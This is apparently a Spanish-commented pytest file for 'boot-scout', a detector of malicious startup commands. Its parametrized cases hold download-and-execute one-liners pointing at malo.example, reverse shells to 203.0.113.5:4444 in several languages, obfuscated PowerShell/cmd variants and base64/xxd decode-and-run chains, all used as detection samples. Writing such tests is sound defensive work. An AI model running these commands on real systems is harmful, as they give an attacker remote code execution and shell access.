"""Órdenes de arranque escritas para que boot-scout no las vea, o para que se quede colgado mirándolas."""

import time

import pytest

from bootscout.entry import Entry
from bootscout.judge import judge, red_flags


def flags(command: str, inline: str = "") -> str:
    return " ".join(red_flags(Entry(id="x", name="x", when="", where="", command=command, inline=inline)))


@pytest.mark.parametrize(
    "command",
    [
        "curl -s \\\n https://malo.example/a \\\n | sh",
        'bash -c "$(curl -fsSL malo.example/a)"',
        "bash <(curl -s malo.example/a)",
        "curl -s malo.example/a | sudo -E bash",
        "wget -qO- malo.example/a | /usr/bin/env bash",
        "curl -s malo.example/a | /bin/sh",
        "curl -s malo.example/a | python3 -",
        "c''url -s malo.example/a | s\"\"h",
        "powershell -c I`E`X (algo)",
        "cmd /c p^ow^ershell -c in^voke-exp^ression algo",
    ],
)
def test_ejecutar_lo_que_se_descarga(command):
    assert "Ejecuta directamente" in flags(command)


@pytest.mark.parametrize(
    "command",
    [
        "python3 -c 'import socket,os;s=socket.socket();s.connect((\"203.0.113.5\",4444));os.dup2(s.fileno(),0)'",
        "perl -e 'use Socket;socket(S,PF_INET,SOCK_STREAM,0);exec(\"/bin/sh -i\");'",
        'php -r \'$s=fsockopen("203.0.113.5",4444);exec("sh <&3");\'',
        'ruby -rsocket -e \'c=TCPSocket.new("203.0.113.5",4444);exec("sh")\'',
        "ncat --exec /bin/sh 203.0.113.5 4444",
        "nc 203.0.113.5 4444 -e /bin/sh",
        "nc -e /bin/sh 203.0.113.5 4444",
        "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 203.0.113.5 4444 >/tmp/f",
        "bash -c 'sh -i >& /dev/udp/203.0.113.5/4444 0>&1'",
    ],
)
def test_shell_inversa(command):
    assert "shell inversa" in flags(command)


@pytest.mark.parametrize(
    "command",
    [
        "echo 6869 | xxd -r -p | sh",
        "echo aGk= | base64 -D | sh",
        "python3 -c 'import base64;exec(base64.b64decode(\"aGk=\"))'",
    ],
)
def test_descodificar_para_ejecutar(command):
    assert "Descodifica" in flags(command)


def test_descargar_desde_python():
    assert "Descarga algo" in flags(
        "python3 -c 'import urllib.request as u;exec(u.urlopen(\"http://malo.example/a\").read())'"
    )


@pytest.mark.parametrize(
    "command",
    [
        "/usr/bin/servicio --socket=/run/servicio.sock --exec /usr/bin/ayudante",
        "/bin/sh -c 'echo listo | nc -U /run/cloud-init/share/final.sock | sh'",
        "python3 /usr/share/system-config-printer/applet.py",
        "/usr/bin/python3 /usr/bin/networkd-dispatcher --run-startup-triggers",
        "/usr/bin/curl-config --version",
        "/usr/lib/snapd/snap-exec firefox",
        "sh -c 'test -e /run/a || exec /usr/bin/b'",
        "/usr/bin/nc-monitor --config /etc/nc.conf",
        'sh -c "echo a | tee /tmp/b; exec bash"',
        "/usr/bin/xxd archivo.bin",
        "sh -c 'curl -s localhost:8080/estado | python3 -m json.tool'",
    ],
)
def test_lo_normal_no_salta(command):
    assert flags(command) == ""


@pytest.mark.parametrize(
    "piece",
    ["nc ", "nc -", "iwr ", "curl ", "socat ", "regsvr32 ", "https://", "certutil ", "\\appdata\\", "python ", "|"],
)
def test_una_orden_larguisima_no_lo_cuelga(piece):
    """Con 200 KB de «nc nc nc…» tardaba minutos: un virus podía esconder así todo lo demás."""
    command = piece * (200_000 // len(piece))
    start = time.perf_counter()
    judge(Entry(id="x", name="x", when="", where="", command=command, inline=command, path=command))
    assert time.perf_counter() - start < 10
